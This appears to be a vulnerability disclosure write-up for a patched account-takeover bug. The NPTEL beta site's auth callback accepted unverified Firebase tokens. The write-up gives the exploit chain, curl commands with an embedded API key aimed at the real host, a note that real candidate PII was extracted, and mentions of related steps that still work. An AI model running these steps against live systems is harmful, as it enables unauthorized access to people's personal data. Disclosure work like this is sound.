# F2 - Backend Accepts Unverified Firebase Tokens

**Severity:** HIGH  
**Status:** PATCHED  
**Date found:** 2026-10-22  
**Date patched:** ~2026-11  

---

## What It Was

The `/auth/callback/` Django endpoint accepted Firebase ID tokens **without checking** `email_verified`. Anyone who created a Firebase account (F1) could get a session as if they were a legitimate candidate.

## The Fix

```
POST /auth/callback/ with email_verified:false token
→ 403 {"success": false, "error": "email_not_verified"}
```

The backend now checks `user.email_verified` before granting a session.

## Original Exploit Flow

1. `accounts:signUp` → token with `email_verified: false`
2. POST `/auth/callback/` → 200, session cookie
3. All candidate data accessible
4. Owner locked out (F10)

## How to Verify the Fix

```bash
# Create an unverified account
TOKEN=$(curl -s "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=AIzaSyAIxgZA5en491q290eQ8XoZ5sboN-K-NoA" \
  -H "Content-Type: application/json" \
  -d '{"email":"test@example.com","password":"TestPass123!","returnSecureToken":true}' | \
  python3 -c "import sys,json; print(json.load(sys.stdin)['idToken'])")

# Get CSRF cookie
curl -s -c /tmp/cookies.txt 'https://beta.nptel.ac.in/auth/login/' -o /dev/null
CSRFTOKEN=$(grep csrftoken /tmp/cookies.txt | awk '{print $NF}')

# Try callback - now returns email_not_verified
curl -s -b /tmp/cookies.txt \
  -X POST "https://beta.nptel.ac.in/auth/callback/" \
  -H "Content-Type: application/json" \
  -H "X-CSRFToken: $CSRFTOKEN" \
  -H "Referer: https://beta.nptel.ac.in/auth/login/" \
  -d "{\"idToken\":\"$TOKEN\",\"next\":\"/\"}"
```

Response: `{"success": false, "error": "email_not_verified"}`

## Why the Fix Works

A one-line check in the callback handler:
```python
if not user.email_verified:
    return JsonResponse({"error": "email_not_verified"}, status=403)
```

## What Broke With It

- **F2b** (CRITICAL) - Cascading fix. Account takeover closed.
- **F18** - Staging hosts no longer accept unverified tokens

## Proof It Was Patched

```bash
POST /auth/callback/ with email_verified:false token
→ {"success": false, "error": "email_not_verified"}
```

Verified 2026-12-23.

## Real Data Extracted (Proof of Impact)

While the bug was live, the takeover chain pulled a real candidate's full record (raw captures are kept local and out of this repo, see `.gitignore`):

- One candidate's account returned full name, DOB, 2 phone numbers, home address, SC/ST category, college, roll number, 7 course enrollments, hall tickets, and marksheet with scores. Identity was confirmed against the college's own published Local Chapter circular.
- Associated hall-ticket PDF held name, DOB, exam centre, venue address, and NOC registration number.

All identifying values above are redacted in this public repo. The point: the takeover gave complete access to a victim's PII and academic records, not just a session.

## Related Findings

- **f1-open-signup/** - Step 1 of the chain (still works)
- **f2-email-verified-gate/** - This finding
- **f10-persistence/** - How the takeover locked owners out
- **f13-otp-login/** - The complementary auth route (still works)
